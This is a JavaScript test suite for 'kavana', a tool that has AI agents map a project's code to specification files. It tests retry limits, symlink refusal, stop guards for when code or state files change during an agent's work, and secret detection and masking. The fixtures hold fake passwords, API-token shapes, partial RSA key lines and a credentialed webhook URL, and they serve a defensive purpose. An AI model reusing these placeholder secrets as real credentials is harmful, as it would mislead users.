  const STOP = S('STOP: THE OUTLINE COULD NOT BE USED, THREE TIMES', ...want, '', ONCE, NEXT(root, ' --retry'), '');
  same('the third time it stops', J([third.code, third.out]), J([0, STOP]));
  outliner(root);
  same('and stays stopped, whatever an agent writes', tool(root, 'next').out, STOP);
  const retried = tool(root, 'next', '--retry');
  same('--retry sets the counts back, and the answer that is there is read', J([first(retried.out), state(root).outline]), J(['STEP: MAP   (0 of 2 parts are mapped)', { fails: 0, done: true }]));
} catch (e) { crashed(e); }

// ================================================================================================ the answers of the mappers
section('a bad answer twice, then a good one');
try {
  const root = atMap();
  store(root);
  pages(root, changed(PAGES_ANSWER, (a) => { delete a.clauses['function:addTool/line:2']; a.left.push({ at: 'app/main.py:19-22', why: 'not-in-kavana', says: 'Saves the tool.' }); }));
  const r = tool(root, 'next');
  same('the slice with the problem alone goes back', J([r.code, r.out]), J([0, MAP_STEP(root, 1, 2, ['pages'])]));
  same('with the lines of the report', J(sent(root, 'pages')), J([AGAIN('pages'), 'clauses with no place in the code:', '  function:addTool/line:2']));
  pages(root, changed(PAGES_ANSWER, (a) => { delete a.clauses['function:addTool/line:2']; }));
  const again = tool(root, 'next');
  same('again, with the new lines', J([again.out, sent(root, 'pages'), state(root).maps.pages]), J([MAP_STEP(root, 1, 2, ['pages'], ['pages']),
    [AGAIN('pages'), 'clauses with no place in the code:', '  function:addTool/line:2', 'code that nothing tells of:', '  app/main.py:19-24'],
    { done: false, fails: 2, up: 2, back: ['clauses with no place in the code:', '  function:addTool/line:2', 'code that nothing tells of:', '  app/main.py:19-24'] }]));
  pages(root);
  const good = tool(root, 'next');
  same('a good answer passes', J([good.out, state(root).maps.pages]), J([MAPPED(root), { done: true, fails: 2, up: 2 }]));
} catch (e) { crashed(e); }

section('the mapping of a slice, three times: the run stops until --retry');
try {
  const root = atMap();
  const bad = changed(PAGES_ANSWER, (a) => { delete a.clauses['page:ToolsPage/webpart:2']; a.left.push({ at: 'app/templates/index.html:5-8', why: 'not-in-kavana', says: 'The form.' }); });
  store(root);
  pages(root, bad);
  tool(root, 'next');
  pages(root, bad);
  tool(root, 'next');
  pages(root, bad);
  const third = tool(root, 'next');
  const STOP = S('STOP: THE MAPPING OF pages DID NOT PASS, THREE TIMES', 'clauses with no place in the code:', '  page:ToolsPage/webpart:2', '', ONCE, NEXT(root, ' --retry'), '');
  same('the third failure stops the run', J([third.code, third.out]), J([0, STOP]));
  pages(root);
  same('and it stays stopped', tool(root, 'next').out, STOP);
  fs.rmSync(path.join(root, '.kavana/reverse/map/pages.json'));
  const retried = tool(root, 'next', '--retry');
  // R44: a new try, and not the same one: the last answer and what was sent back with it are gone
  same('--retry asks the mapper anew', J([retried.out, sent(root, 'pages'), state(root).maps.pages.fails, there(root, '.kavana/reverse/map/pages.last.json'), read(root, '.kavana/reverse/map/pages-request.md').includes('last answer')]),
    J([MAP_STEP(root, 1, 2, ['pages'], ['pages']), [], 0, false, false]));
} catch (e) { crashed(e); }

section('a broken answer is a problem of its slice alone');
try {
  const root = atMap();
  store(root);
  pages(root, '{ "clauses": { "function:addTool/line:1": [ }');
  const r = tool(root, 'next');
  const back = sent(root, 'pages');
  ok(r.out === MAP_STEP(root, 1, 2, ['pages']) && back.length === 2 && back[0] === AGAIN('pages') && back[1].startsWith('the answer is not valid JSON: ') && state(root).maps.store.done === true,
    'broken JSON sends back one slice of two ' + J([r.out, back]));
  pages(root, 'I mapped it all.');
  tool(root, 'next');
  ok(sent(root, 'pages')[1].startsWith('no answer found. '), 'and no answer at all too ' + J(sent(root, 'pages')));
  pages(root);
  same('then a good one', tool(root, 'next').out, MAPPED(root));
  // a last answer that somebody broke is a problem of its slice at the next check
  put(root, { '.kavana/reverse/map/store.last.json': 'broken' });
  ok(first(tool(root, 'next').out) === 'STOP: KAVANA.JSON OR FILES IN .KAVANA CHANGED WHILE AN AGENT WORKED. Nothing was written.', 'R50: no agent writes it');
  same('a broken .last.json sends its slice back', tool(root, 'next', '--retry').out, MAP_STEP(root, 1, 2, ['store']));
} catch (e) { crashed(e); }

section('each line of the report goes to the slices that it belongs to');
try {
  const round = (label, pagesAnswer, storeAnswer, site, storeKav, want) => {
    const root = atMap();
    pages(root, pagesAnswer, site);
    store(root, storeAnswer, storeKav);
    const r = tool(root, 'next');
    const to = agents(r.out);
    same(label, J([to, to.map((s) => sent(root, s).slice(1))]), J([want.map((w) => w[0]), want.map((w) => w[1])]));
  };
  round('lines of the code of one slice', PAGES_ANSWER, changed(STORE_ANSWER, (a) => { a.left = []; }), SITE_DONE, undefined,
    [['store', ['code that nothing tells of:', '  app/static/style.css:1-2']]]);
  round('a way in that an answer left out as setup', PAGES_ANSWER, changed(STORE_ANSWER, (a) => { a.left.push({ at: 'app/schema.sql:1', why: 'setup', says: 'x' }); }), SITE_DONE, undefined,
    [['store', ['ways in and out that were left out as setup:', '  app/schema.sql:1 [table write] DROP TABLE IF EXISTS tool;']]]);
  round('a name that the source does not have, to the answer that names it', changed(PAGES_ANSWER, (a) => { a.gaps.push({ at: 'page:Nope', says: 'x' }); }), STORE_ANSWER, SITE_DONE, undefined,
    [['pages', ['names that the source does not have:', '  page:Nope']]]);
  round('a place that is not in the code, to the answer that names it', PAGES_ANSWER, changed(STORE_ANSWER, (a) => { a.clauses['function:removeTool/line:1'] = ['app/main.py:25-99']; }), SITE_DONE, undefined,
    [['store', ['places that are not in the code:', '  function:removeTool/line:1: app/main.py has 30 lines, and the place asks for 25-99']]]);
  round('a secret, to the slice of its Kavana file', PAGES_ANSWER, STORE_ANSWER, SITE_DONE, { 'kavana/store.kav': STORE + '// sk-' + 'a1'.repeat(12) + '\n' },
    [['store', ['texts that look like a secret:', '  kavana/store.kav:7']]]);
  round('"to map" that is left, to the slice of its Kavana file', PAGES_ANSWER, STORE_ANSWER, SITE_DONE.replace('"remove the tool with this id, then show the list again"', '"to map"'), undefined,
    [['pages', ['errors of stage 1:', '  kavana/site.kav:13:5  nobody described this yet']]]);
  const KEY = 'sk-' + 'a1'.repeat(12);
  round('a secret that a gap says, to the slice whose answer names the address', changed(PAGES_ANSWER, (a) => { a.gaps.push({ at: 'page:ToolsPage', says: 'The key ' + KEY + ' is in it.' }); }), STORE_ANSWER, SITE_DONE, undefined,
    [['pages', ['texts that look like a secret:', '  "says" of gaps page:ToolsPage']]]);
  round('a secret that an entry of left says, to the slice that leaves the lines out', PAGES_ANSWER, changed(STORE_ANSWER, (a) => { a.left[0].says = 'The key is ' + KEY + '.'; }), SITE_DONE, undefined,
    [['store', ['texts that look like a secret:', '  "says" of left app/static/style.css:1-2']]]);
  round('lines that two slices hold, and lines of one', changed(PAGES_ANSWER, (a) => { a.clauses['function:addTool/line:2'] = ['app/main.py:19-19']; }),
    changed(STORE_ANSWER, (a) => { a.clauses['database:ShedData/engine'] = ['app/schema.sql:3']; }), SITE_DONE, undefined,
    [['pages', ['code that nothing tells of:', '  app/main.py:20-24']], ['store', ['code that nothing tells of:', '  app/schema.sql:1-2']]]);
  round('a problem with no owner goes to all', PAGES_ANSWER, STORE_ANSWER, SITE_DONE, { 'kavana/store.kav': STORE, 'kavana/extra.kav': '// xoxb-123456\n' },
    [['pages', ['texts that look like a secret:', '  kavana/extra.kav:1']], ['store', ['texts that look like a secret:', '  kavana/extra.kav:1']]]);
} catch (e) { crashed(e); }

section('"to map" is refused by kavana record too');
try {
  const root = atMap();
  pages(root, PAGES_ANSWER, SITE_DONE.replace('"a form that adds a tool by its name"', '"to map"'));
  store(root);
  tool(root, 'next');
  const places = tool(root, 'places', path.join(root, '.kavana/reverse/map/pages.last.json'), path.join(root, '.kavana/reverse/map/store.last.json'));
  ok(places.code === 1 && places.out.includes('\nerrors of stage 1:\n  kavana/site.kav:5:17  nobody described this yet\n') && places.out.endsWith('\n1 problem(s)\n'), 'kavana places says so ' + J(places.out + places.err));
  reviewed(root);
  const r = tool(root, 'record');
  same('and record refuses', J([r.code, r.err]), J([2, 'kavana: the mapping has 1 problem(s). Run  kavana verify  to see them. Nothing was recorded.\n']));
} catch (e) { crashed(e); }

// ================================================================================================ the code during a run
section('the code changes while it is being mapped');
try {
  const CHANGED = (root, lines) => S('STOP: THE CODE CHANGED WHILE IT WAS BEING MAPPED. Nothing was written.', ...lines,
    'Mapping never changes the code. Tell the user. If the user made this change, run:', NEXT(root, ' --ok'), 'If not, put the file back first, for example with git.', '');
  const root = atMap();
  put(root, { 'app/main.py': APP['app/main.py'] + '# more\n', 'app/extra.py': 'y = 2\n' });
  fs.rmSync(path.join(root, 'app/static/style.css'));
  const was = snapshot(root), r = tool(root, 'next');
  same('a changed, a new and a deleted file stop the run', J([r.code, r.out, r.err]), J([0, CHANGED(root, ['app/extra.py   (new)', 'app/main.py   (changed)', 'app/static/style.css   (gone)']), '']));
  ok(snapshot(root) === was, 'and nothing is written');
  const retried = tool(root, 'next', '--retry');
  ok(retried.out === r.out && snapshot(root) === was, '--retry does not pass the guard');
  const took = tool(root, 'next', '--ok');
  same('--ok takes the code as it is now', J([took.out, Object.keys(state(root).code).sort()]), J([MAP_STEP(root, 0, 2, ['pages', 'store']), ['app/extra.py', 'app/main.py', 'app/schema.sql', 'app/templates/index.html']]));
  ok(sent(root, 'pages').length === 0 && sent(root, 'store').length === 0, 'a slice that nobody has mapped is not told of the change');

  // after the maps: a slice with a changed file is mapped again, the other one is not
  const late = atMap();
  pages(late);
  store(late);
  tool(late, 'next');
  put(late, { 'app/schema.sql': APP['app/schema.sql'].replace('name TEXT NOT NULL', 'name TEXT NOT NULL UNIQUE') });
  same('a change after the maps', tool(late, 'next').out, CHANGED(late, ['app/schema.sql   (changed)']));
  const ok1 = tool(late, 'next', '--ok');
  same('--ok maps the slice of the file again', J([ok1.out, sent(late, 'store')]), J([MAP_STEP(late, 1, 2, ['store']), [AGAIN('store'), 'the code of app/schema.sql changed since that answer: take every line number from the files as they are now']]));
  store(late);
  same('and the new answer passes', tool(late, 'next').out, MAPPED(late));

  // an answer that was not read yet was made from the code before the change
  const unread = atMap();
  pages(unread);
  put(unread, { 'app/main.py': '# first\n' + APP['app/main.py'] });
  tool(unread, 'next');
  const ok2 = tool(unread, 'next', '--ok');
  same('--ok asks again for an answer that was not read', J([ok2.out, sent(unread, 'pages'), there(unread, '.kavana/reverse/map/pages.json'), there(unread, '.kavana/reverse/map/pages.last.json')]),
    J([MAP_STEP(unread, 0, 2, ['pages', 'store']), [AGAIN('pages'), 'the code of app/main.py changed since that answer: take every line number from the files as they are now'], false, true]));

  // a .env that changes is not code, and a test in "leave" neither
  const quiet = atMap();
  put(quiet, { '.env': 'SECRET_KEY=other\n', 'tests/test_app.py': 'x\n', 'README.md': 'x\n' });
  same('files that are not in scope do not stop the run', tool(quiet, 'next').out, MAP_STEP(quiet, 0, 2, ['pages', 'store']));
} catch (e) { crashed(e); }

// ================================================================================================ where nothing can be done
section('no code, much code, and a state that is not as the tool writes it');
try {
  const EXISTING = J({ kavana: '0.1', source: 'kavana', code: 'existing', output: '.' });
  const empty = folder({ 'kavana.json': EXISTING, 'kavana/a.md': '', 'README.md': '# x\n' });
  const was = snapshot(empty), r = tool(empty, 'next');
  same('no code to map: nothing is written', J([r.code, r.out, snapshot(empty) === was]), J([0, 'STOP: THERE IS NO CODE TO MAP. Nothing was written.\nNo file of code is in scope: see "leave" in kavana.json, and that this folder holds the code.\nTo have a kind or a file read, name it in "read" in kavana.json.\n', true]));
  const bare = tool(empty, 'check');
  same('another command still asks for Kavana files', J([bare.code, bare.err]), J([1, 'kavana: no .kav files in ' + path.join(empty, 'kavana') + '\n']));

  const files = { 'kavana.json': EXISTING, 'kavana/a.md': '', 'web/a/big.js': 'x\n'.repeat(12000), 'web/b.js': 'x\n'.repeat(2000), 'api/c.py': 'x\n'.repeat(1001) };
  const huge = folder(files), before = snapshot(huge, KAVANA_OWN), h = tool(huge, 'next');
  ok(h.code === 0 && first(h.out) === 'STEP: PLAN   (3 files, 15001 lines of code)' && there(huge, '.kavana/areas-plan/request.md') && !there(huge, 'kavana/areas.json') && snapshot(huge, KAVANA_OWN) === before,
    'more than 15,000 lines: the areas are planned first, and no file of the code is changed ' + J([h.code, h.out, h.err]));
  const fits = folder({ ...files, 'api/c.py': 'x\n'.repeat(1000) });
  plan(fits);
  ok(first(tool(fits, 'next').out) === 'STEP: OUTLINE   (3 files, 15000 lines of code)' && !there(fits, 'kavana/areas.json'), '15,000 lines are taken in one mapping');

  const odd = atOutline();
  put(odd, { '.kavana/reverse.json': '{ "form": 1 }' });
  const o = tool(odd, 'next');
  ok(o.code === 1 && o.out === '' && o.err.startsWith('kavana: .kavana/reverse.json is not as the tool writes it: ') && !/\n {4}at /.test(o.err), 'a state of another shape is named ' + J(o.err));
  put(odd, { '.kavana/reverse.json': JSON.stringify({ form: 1, code: {}, outline: { fails: 0, done: true }, slices: [{ name: '../../x', kav: [], code: [] }], maps: {}, checked: {}, open: [], reviewFails: 0, done: false }) });
  ok(tool(odd, 'next').err.includes('"slices" is not a list of slices'), 'the name of a slice that is no name of a file is refused');
  put(odd, { '.kavana/reverse.json': 'no json' });
  ok(tool(odd, 'next').err.includes('it is not valid JSON'), 'and no JSON at all');
} catch (e) { crashed(e); }

section('a new run does not read the answers of an earlier one');
try {
  const root = atMap();
  pages(root);
  store(root);
  fs.rmSync(path.join(root, '.kavana/reverse.json'));
  put(root, { '.kavana/reverse/outline.json': JSON.stringify(OUTLINE) });
  const r = tool(root, 'next');
  ok(first(r.out).startsWith('STEP: OUTLINE') && !there(root, '.kavana/reverse/outline.json') && !there(root, '.kavana/reverse/map/pages.json') && read(root, 'kavana/site.kav') === SITE_DONE,
    'with no state the outline is asked for, the old answers are gone, and the Kavana files stay ' + J(r.out + r.err));
} catch (e) { crashed(e); }

section('the settings that replace the effort and the model of the agents');
try {
  const root = folder(APP);
  tool(root, 'init', '--existing');
  const r = toolEnv(root, ['next'], { CLAUDE_CODE_EFFORT_LEVEL: 'high', CLAUDE_CODE_SUBAGENT_MODEL: 'haiku' });
  const lines = r.out.split('\n');
  ok(lines[1].startsWith('FOR THE USER: CLAUDE_CODE_EFFORT_LEVEL is set to "high"') && lines[2].startsWith('FOR THE USER: CLAUDE_CODE_SUBAGENT_MODEL is set to "haiku"') && lines[3].startsWith('Start the agent kavana-map-planner.'),
    'the step tells the user, as the steps of a build do ' + J(r.out));
} catch (e) { crashed(e); }

// ================================================================================================ R14 and R15
section('R14: kavana next writes through no link');
const LINK = (p) => 'kavana: ' + p + ' is a link, and no command writes through a link: it may lead into the code. Nothing was written. Put a file or a folder of its own in its place, and run the command again.\n';
function made(what, make) { try { make(); return true; } catch (e) { skipped++; console.log('  skip: ' + what + ': no link can be made on this system (' + e.code + ')'); return false; } }
const link = (root, name, to, kind) => made(name, () => { const at = path.join(root, name); fs.rmSync(at, { recursive: true, force: true }); fs.mkdirSync(path.dirname(at), { recursive: true }); fs.symlinkSync(path.join(root, to), at, kind); });
function refused(label, root, args, name) {
  const was = snapshot(root), r = tool(root, ...args);
  same(label, J([r.code, r.out, r.err, snapshot(root) === was]), J([2, '', LINK(name), true]));
}
try {
  let root = folder(APP);
  tool(root, 'init', '--existing');
  if (link(root, '.kavana/areas-plan', 'app', 'junction')) refused('.kavana/areas-plan -> a folder of code: no planner is asked', root, ['next'], '.kavana/areas-plan');
  root = folder(APP);
  tool(root, 'init', '--existing');
  plan(root);
  if (link(root, '.kavana/reverse', 'app', 'junction')) refused('.kavana/reverse -> a folder of code', root, ['next'], '.kavana/reverse');
  root = atOutline();
  outliner(root);
  if (link(root, '.kavana/reverse/map', 'app', 'junction')) refused('.kavana/reverse/map -> a folder of code, after the outline: the answer stays, and the state', root, ['next'], '.kavana/reverse/map');
  root = atMap();
  put(root, { 'app/other.kav': SITE });
  if (link(root, 'kavana/site.kav', 'app/other.kav')) refused('a Kavana file that is a link: no mapper is told to write into it', root, ['next'], 'kavana/site.kav');
  root = atOutline();
  if (link(root, '.kavana/reverse/outline.json', 'app/main.py')) refused('the answer of the outliner -> a file of code', root, ['next'], '.kavana/reverse/outline.json');
} catch (e) { crashed(e); }

section('R15: the tests of a project go into "leave"');
try {
  const root = folder({
    'main.py': 'x\n', 'tests/a.py': 'x\n', 'test/b.py': 'x\n', 'web/__tests__/c.js': 'x\n', 'web/src/spec/d.ts': 'x\n', 'e2e/e.ts': 'x\n',
    'a/b/test/f.py': 'x\n', 'a/b/c/tests/test_deep.py': 'x\n', 'a/b/c/tests/helper.py': 'x\n',
    'app/test_app.py': 'x\n', 'app/app_test.go': 'x\n', 'app/App.test.jsx': 'x\n', 'app/app.spec.ts': 'x\n', 'conftest.py': 'x\n', 'app/testing.py': 'x\n', 'app/latest.py': 'x\n', 'app/contest_rules.py': 'x\n',
    'node_modules/tests/m.js': 'x\n', '.hidden/tests/h.py': 'x\n', 'kavana/a.md': 'x\n'
  });
  const r = tool(root, 'init', '--existing');
  same('the folders down to the third level whole, elsewhere the files of tests', J(JSON.parse(read(root, 'kavana.json')).leave),
    J(['a/b/c/tests/test_deep.py', 'a/b/test/', 'app/App.test.jsx', 'app/app.spec.ts', 'app/app_test.go', 'app/test_app.py', 'conftest.py', 'e2e/', 'test/', 'tests/', 'web/__tests__/', 'web/src/spec/']));
  plan(root);
  tool(root, 'next');
  same('and they are not mapped', J(Object.keys(state(root).code).sort()), J(['a/b/c/tests/helper.py', 'app/contest_rules.py', 'app/latest.py', 'app/testing.py', 'main.py']));
  const none = folder({ 'main.py': 'x\n' }), n = tool(none, 'init', '--existing');
  ok(!n.out.includes('The tests of the project') && J(JSON.parse(read(none, 'kavana.json')).leave) === '[]', 'no tests: an empty list, and nothing said of them');
} catch (e) { crashed(e); }

// ================================================================================================ R18 and R19
section('R18: a text given to a name is no secret when it is a message, a label or an address');
try {
  const conf = S('errors["password"] = "Password is required."', 'labels = {"password": "Password"}', 'ROUTES = {"forgot_password": "/forgot-password"}', 'api_key = "apikey_header"',
    'token = "not a token at all"', 'password = "hunter2hunter2"', 'DB_PASSWORD = "letmeinplease"', 'PASSWORD_2 = "password123"', 'token = "tok\\tline-9999"', '');
  const quoted = ['Password is required.', 'Password', '/forgot-password', 'apikey_header', 'not a token at all', 'hunter2hunter2', 'letmeinplease', 'password123', 'tok\\tline-9999'];
  const root = folder({ 'kavana.json': EXISTING, 'app/conf.py': conf, 'kavana/site.kav': S('website Blog """', ...quoted, '""" {', '}', '') });
  const settings = { left: [{ at: 'app/conf.py', why: 'not-in-kavana', says: 'Settings.' }] };
  same('the message, the label and the address may stand in a .kav; the passwords are found', J(listed(placesFor(root, settings).out, 'texts that look like a secret')),
    J(['kavana/site.kav:7', 'kavana/site.kav:8', 'kavana/site.kav:9', 'kavana/site.kav:10']));
  put(root, { 'kavana/site.kav': S('website Blog {', '}', '// sk-' + 'a1'.repeat(12), '') });
  same('a shape of a secret always counts, also in a comment', J(listed(placesFor(root, settings).out, 'texts that look like a secret')), J(['kavana/site.kav:3']));
} catch (e) { crashed(e); }

section('R19: the about of an api entry needs a place; the about of a table does not');
try {
  const root = atMap();
  const site = SITE_DONE + S('api {', '    listTools({ human: "every tool by its name" })', '}', '');
  pages(root, PAGES_ANSWER, site);
  store(root);
  const r = tool(root, 'next');
  same('an api entry with no place goes back, and the table with its about does not', J([r.out, sent(root, 'pages')]), J([MAP_STEP(root, 1, 2, ['pages']), [AGAIN('pages'), 'clauses with no place in the code:', '  api:listTools/about']]));
  ok(tool(root, 'verify').out.includes('\nclauses with no place in the code:\n  api:listTools/about\n'), 'kavana verify lists it');
  pages(root, changed(PAGES_ANSWER, (a) => { a.clauses['api:listTools/about'] = ['app/main.py:8-11']; }), site);
  same('with its place it passes', tool(root, 'next').out, MAPPED(root));
  ok(read(root, '.kavana/reverse/map/pages-request.md').includes('\napi:listTools/about    (kavana/site.kav, line 16)\n'), 'and the request asked for it');
} catch (e) { crashed(e); }

// ================================================================================================ R20: secrets
section('R20: no secret stands in the mapping, in places.json, in a request or in the output');
try {
  const KEY1 = 'MIIEpAIBAAKCAQEA0Z3VS5JJcds3xfnygWyF8Pbn', KEY2 = 'aFDrBz9vFQZjzc4uHxGUp7kXLjjpCQf2yIv5u4iX';
  const settings = (dev, horse, url, a, b, k1, k2) => S('import os', '', "SECRET_KEY = '" + dev + "'", 'DB_PASSWORD = "' + horse + '"', 'DATABASE_URL = "postgresql://admin:' + url + '@db.local:5432/shop"',
    'API_TOKEN = "' + a + '"', 'API_TOKEN = "' + b + '"', 'SIGNING = """-----BEGIN RSA PRIVATE KEY-----', k1, k2, '-----END RSA PRIVATE KEY-----"""', '');
  const main = (dev, hook, token) => S('from flask import Flask', 'import requests', '', 'app = Flask(__name__)', 'app.config["SECRET_KEY"] = "' + dev + '"', '', '',
    '@app.route("/ping", methods=["POST"])', 'def ping():', '    requests.post("https://bot:' + hook + '@hooks.example.org/x", data={"token": "' + token + '"})', '    return "ok"', '');
  const VALUES = ["'dev'", '"dev"', 'correct horse battery staple', 'pw-9f3k2', KEY1, KEY2, 's3cr3t-77x', 'tok-555-777', 'aaaa-1111', 'bbbb-2222', 'yml-secret-abc123', 'env-secret-776655'];
  const root = folder({ 'app/settings.py': settings('dev', 'correct horse battery staple', 'pw-9f3k2', 'aaaa-1111', 'bbbb-2222', KEY1, KEY2), 'app/main.py': main('dev', 's3cr3t-77x', 'tok-555-777'),
    'app/config.yml': 'password: yml-secret-abc123\n', '.env': 'API_TOKEN=env-secret-776655\n' });
  const kav = S('@html @python @css', 'website Shop {', '}', 'function ping() {', '    "to map"', '    "to map"', '}', '');
  const done = kav.replace('"to map"', '"tell the hook that somebody pinged"').replace('"to map"', '"answer ok"');
  const answer = { clauses: { 'function:ping/line:1': ['app/main.py:8-10'], 'function:ping/line:2': ['app/main.py:11', 'app/settings.py:7'] },
    left: [{ at: 'app/settings.py:1-5', why: 'setup', says: 'The settings.' }, { at: 'app/settings.py:6', why: 'setup', says: 'A token.' }, { at: 'app/settings.py:8-11', why: 'not-in-kavana', says: 'A key.' }, { at: 'app/main.py:1-5', why: 'setup', says: 'Starts the app.' }], gaps: [] };
  const printed = [];
  const run = (...args) => { const r = tool(root, ...args); printed.push(r.out, r.err); return r; };
  run('init', '--existing');
  plan(root, (r, ...a) => run(...a));
  run('next');
  outliner(root, { slices: [{ name: 'all', kav: ['kavana/shop.kav'], code: ['app/main.py', 'app/settings.py'] }] }, { 'kavana/shop.kav': kav });
  run('next');
  const request = read(root, '.kavana/reverse/map/all-request.md');
  ok(request.includes('\napp/main.py:10 [call out] requests.post("https://bot:…@hooks.example.org/x", data={"token": "…"})\n'), 'the line of a way in a request is masked ' + J(request.slice(request.indexOf('WAYS'), request.indexOf('ANSWER'))));
  mapper(root, 'all', answer, { 'kavana/shop.kav': done });
  same('the mapping passes', run('next').out, MAPPED(root));
  const places = JSON.parse(read(root, '.kavana/places.json'));
  same('two lines that the masking makes alike are told apart by nth', J(places.clauses['function:ping/line:2'].filter((x) => x.file === 'app/settings.py').map((x) => [x.mark, x.nth, x.of])), J([['API_TOKEN = "…"', 2, 2]]));
  same('the marks are masked', J([places.left.map((x) => x.mark), places.clauses['function:ping/line:1'][0].mark]),
    J([['import os', 'API_TOKEN = "…"', '…', 'from flask import Flask'], '@app.route("/ping", methods=["POST"])']));
  // every file that Kavana made or that the run wrote, at each step, and everything that was printed. The mapping is
  // recorded by hand too, in the middle of the run
  const written = [];
  const collect = () => (function walk(at) {
    for (const e of fs.readdirSync(path.join(root, at), { withFileTypes: true })) {
      const f = at ? at + '/' + e.name : e.name;
      if (e.isDirectory()) { if (f !== 'app') walk(f); } else if (f !== '.env') written.push([f, read(root, f)]);
    }
  })('');
  collect();
  ok(reviewed(root).code === 0 && run('record').code === 0 && run('verify').out.endsWith('\nNOT READ (1)\n  .yml 1: app/config.yml\n\nthe mapping is complete for the files that were read\n'), 'it records and verifies by hand');
  same('then the sheet of the checker', run('next').out, CHECK_STEP(root, 0, 1, ['all']));
  const secretSheet = sheet(root, 'all');
  ok(secretSheet.includes('\n… stands for a value that is hidden because it may be a secret. Do not judge it and do not report it.\n') && secretSheet.includes('\n   6  API_TOKEN = "…"\n') && secretSheet.includes('\n   8  …\n'),
    'its code is masked, and it says so ' + J(secretSheet));
  run('verify', '--sheets');
  collect();
  checked(root, { all: 'passed' });
  ok(first(run('next').out) === 'DONE: THE CODE IS MAPPED TO KAVANA. No file of the code was changed.', 'and the run is done');
  run('verify');
  run('verify', '--json');
  collect();
  const leaks = [];
  for (const v of VALUES) for (const [name, text] of written.concat(printed.map((t, i) => ['output ' + i, t]))) if (text.includes(v)) leaks.push(v + ' in ' + name);
  ok(!leaks.length && ['kavana/kavana-map.json', '.kavana/review-request.md', '.kavana/reverse/check/all.md', '.kavana/reverse/check/shop.kav.md', '.kavana/ide/after-review.html'].every((f) => written.some(([n]) => n === f)),
    'no value of a secret stands in any of them ' + J(leaks) + ' ' + J([...new Set(written.map(([n]) => n))]));
  // a secret that changes is no change: of the places, of the files, and of the guard of a run
  put(root, { 'app/settings.py': settings('prod-123456', 'a new one with spaces', 'other-pw', 'cccc-3333', 'dddd-4444', KEY2, KEY1), 'app/main.py': main('prod-123456', 'n3w-hook-pw', 'tok-000-111') });
  same('the places are found again, after the secrets changed', run('verify').out.split('\n').filter((x) => x.startsWith('places whose') || x.startsWith('places that are not') || x === 'the mapping is complete for the files that were read').join(' | '),
    'places that are not in the code: none | places whose code changed: none | the mapping is complete for the files that were read');
  same('and after the run, nothing changed since the mapping', first(run('next').out), 'DONE: NOTHING CHANGED SINCE THE MAPPING');
} catch (e) { crashed(e); }

section('R20: what an entry of left or gaps says is read too, and config values without quotes are masked');
try {
  const root = folder({ 'kavana.json': EXISTING, 'app/a.py': 'x = 1\nAPI_TOKEN = "zz-998877-zz"\n', 'kavana/site.kav': S('@html @python @css', 'website Shop {', '}', 'function ping() {', '    "answer ok"', '}', '') });
  const r = placesFor(root, { clauses: { 'function:ping/line:1': ['app/a.py:1'] }, left: [{ at: 'app/a.py:2', why: 'setup', says: 'Sets zz-998877-zz.' }], gaps: [{ at: 'function:ping', says: 'The key is sk-' + 'a1'.repeat(12) + ' here.' }] });
  same('both are found, and named without their text', J([listed(r.out, 'texts that look like a secret'), r.out.includes('zz-998877-zz'), r.out.includes('a1a1')]), J([['"says" of left app/a.py:2-2', '"says" of gaps function:ping'], false, false]));

  // maskSecrets itself: a settings file holds values with no quotes (no file of that kind is code, so this calls the function)
  const context = vm.createContext({});
  vm.runInContext(['core1.js', 'core2.js', 'core3.js', 'core4.js', 'reverse.js'].map((f) => fs.readFileSync(path.join(dir, f), 'utf8')).join('\n') + '\n;globalThis.K = { maskSecrets, maskText };', context);
  const mask = context.K.maskSecrets;
  same('a value with no quotes in a yml, ini or properties file', J([mask('a.yml', '  db_password: hunter2 # old'), mask('a.ini', 'API_KEY=abc'), mask('a.properties', 'app.secret = x y'), mask('a.py', 'password = other_name'), mask('a.yaml', 'password: "quoted value"'), mask('a.yml', 'password:')]),
    J(['  db_password: …', 'API_KEY=…', 'app.secret = …', 'password = other_name', 'password: "…"', 'password:']));
  same('an empty text stays, a short one goes, and a whole key is masked', J([mask('a.py', 'password = ""'), mask('a.py', "token = 'x'"), mask('a.js', 'const k = "xoxb-12345-abcdef";'), mask('a.py', 'url = "redis://:pw@host"')]),
    J(['password = ""', "token = '…'", 'const k = "…";', 'url = "redis://:…@host"']));
  same('a -----BEGIN that nothing ends is masked alone', J(context.K.maskText('a.py', 'if x.startswith("-----BEGIN"):\n    y = 1\n')), J('…\n    y = 1\n'));
} catch (e) { crashed(e); }

section('R20: init --existing leaves out what .gitignore names plainly');
try {
  const root = folder({ '.gitignore': S('# local', 'instance/', '*.log', '/secret_settings.py', 'local/data.json', '!keep.py', 'data?.py', '[ab].py', 'missing/', '.env', 'node_modules/', 'tests/', ''),
    'instance/config.py': 'SECRET_KEY = "x"\n', 'secret_settings.py': 'x = 1\n', 'local/data.json': '{}', 'keep.py': 'x\n', '.env': 'A=1\n', 'tests/t.py': 'x\n', 'main.py': 'x = 1\n', 'a.py': 'x = 2\n' });
  const r = tool(root, 'init', '--existing');
  same('the leave list: the tests, then what .gitignore names, a wildcard too', J(JSON.parse(read(root, 'kavana.json')).leave), J(['tests/', 'instance/', 'secret_settings.py', 'local/data.json', 'a.py']));
  ok(r.out.includes('\n              What .gitignore names plainly is in "leave" too:\n                instance/\n                secret_settings.py\n                local/data.json\n                a.py\n'), 'and it is printed ' + J(r.out + r.err));
  plan(root);
  tool(root, 'next');
  same('what is left out is not mapped', J(Object.keys(state(root).code).sort()), J(['keep.py', 'main.py']));
} catch (e) { crashed(e); }

// ================================================================================================ R21: the text of a file
section('R21: UTF-16 of both ends, windows-1255, and a file that is no text');
try {
  const code = S('from flask import Flask', 'app = Flask(__name__)', '@app.route("/x")', 'def x():', '    db.execute("INSERT INTO t VALUES (1)")', 'API_TOKEN = "utf16-token-123"', '');
  const le = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(code, 'utf16le')]), be = Buffer.concat([Buffer.from([0xfe, 0xff]), Buffer.from(code, 'utf16le').swap16()]);
  const root = folder({ 'kavana.json': EXISTING, 'app/le.py': le, 'app/be.py': be, 'kavana/site.kav': S('website Shop {', '}', 'function ping() {', '    "answer utf16-token-123"', '}', '') });
  const r = placesFor(root, { clauses: { 'function:ping/line:1': ['app/le.py:1'] }, left: [{ at: 'app/le.py', why: 'setup', says: 'x' }, { at: 'app/be.py', why: 'setup', says: 'x' }], gaps: [] });
  same('the routes and the table writes are found', J(listed(r.out, 'ways in and out that were left out as setup')),
